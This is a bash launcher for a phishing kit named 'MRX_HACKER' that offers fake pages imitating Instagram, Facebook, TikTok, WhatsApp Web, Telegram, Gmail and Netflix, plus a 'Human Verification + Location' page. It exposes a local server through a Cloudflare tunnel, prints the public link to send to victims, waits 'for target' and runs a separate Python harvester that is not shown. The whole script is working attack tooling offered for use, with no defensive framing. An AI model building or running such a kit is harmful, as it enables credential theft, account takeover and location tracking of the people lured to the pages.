#!/bin/bash
VERSION="2.4"

banner() {
    clear
    echo -e "\e[1;31m"
    echo "███╗   ███╗██████╗ ██╗  ██╗    ██╗  ██╗ █████╗  ██████╗██╗  ██╗███████╗██████╗ "
    echo "████╗ ████║██╔══██╗╚██╗██╔╝    ██║  ██║██╔══██╗██╔════╝██║ ██╔╝██╔════╝██╔══██╗"
    echo "██╔████╔██║██████╔╝ ╚███╔╝     ███████║███████║██║     █████╔╝ █████╗  ██████╔╝"
    echo "██║╚██╔╝██║██╔══██╗ ██╔██╗     ██╔══██║██╔══██║██║     ██╔═██╗ ██╔══╝  ██╔══██╗"
    echo "██║ ╚═╝ ██║██║  ██║██╔╝ ██╗    ██║  ██║██║  ██║╚██████╗██║  ██╗███████╗██║  ██║"
    echo "╚═╝     ╚═╝╚═╝  ╚═╝╚═╝  ╚═╝    ╚═╝  ╚═╝╚═╝  ╚═╝ ╚═════╝╚═╝  ╚═╝╚══════╝╚═╝  ╚═╝"
    echo -e "\e[1;34m---------------------------------------------------------------"
    echo " Tool     : MRX_HACKER v${VERSION}"
    echo " Coded by : Mamun"
    echo " GitHub   : zxmoon76-sys"
    echo -e "---------------------------------------------------------------\e[0m"
}

banner

echo -e "\e[1;32m[1]\e[0m Instagram"
echo -e "\e[1;32m[2]\e[0m Facebook"
echo -e "\e[1;32m[3]\e[0m Human Verification + Location"
echo -e "\e[1;32m[4]\e[0m TikTok"
echo -e "\e[1;32m[5]\e[0m WhatsApp Web"
echo -e "\e[1;32m[6]\e[0m Telegram (New)"
echo -e "\e[1;32m[7]\e[0m Gmail / Google (New)"
echo -e "\e[1;32m[8]\e[0m Netflix (New)"
echo -e "\e[1;31m[0]\e[0m Exit"
echo ""
read -p "Select Target Page >> " opt

if [ "$opt" = "0" ]; then
    exit 0
fi

export TARGET_MODE=$opt

echo -e "\e[1;33m[*] Starting Cloudflare Tunnel...\e[0m"
cloudflared tunnel --url http://127.0.0.1:8080 > link.log 2>&1 &
CL_PID=$!

sleep 7
LINK=$(grep -o 'https://[^ ]*\.trycloudflare.com' link.log | head -n 1)

if [ -z "$LINK" ]; then
    echo -e "\e[1;31m[!] Tunnel failed. Is cloudflared installed?\e[0m"
    kill $CL_PID 2>/dev/null
    exit 1
fi

banner
echo -e "\e[1;32m[*] Public Link : \e[1;36m$LINK\e[0m"
echo -e "\e[1;37m[*] Waiting for target... (Ctrl+C to stop)\e[0m\n"

python3 mrx_hacker.py

kill $CL_PID 2>/dev/null
rm -f link.log
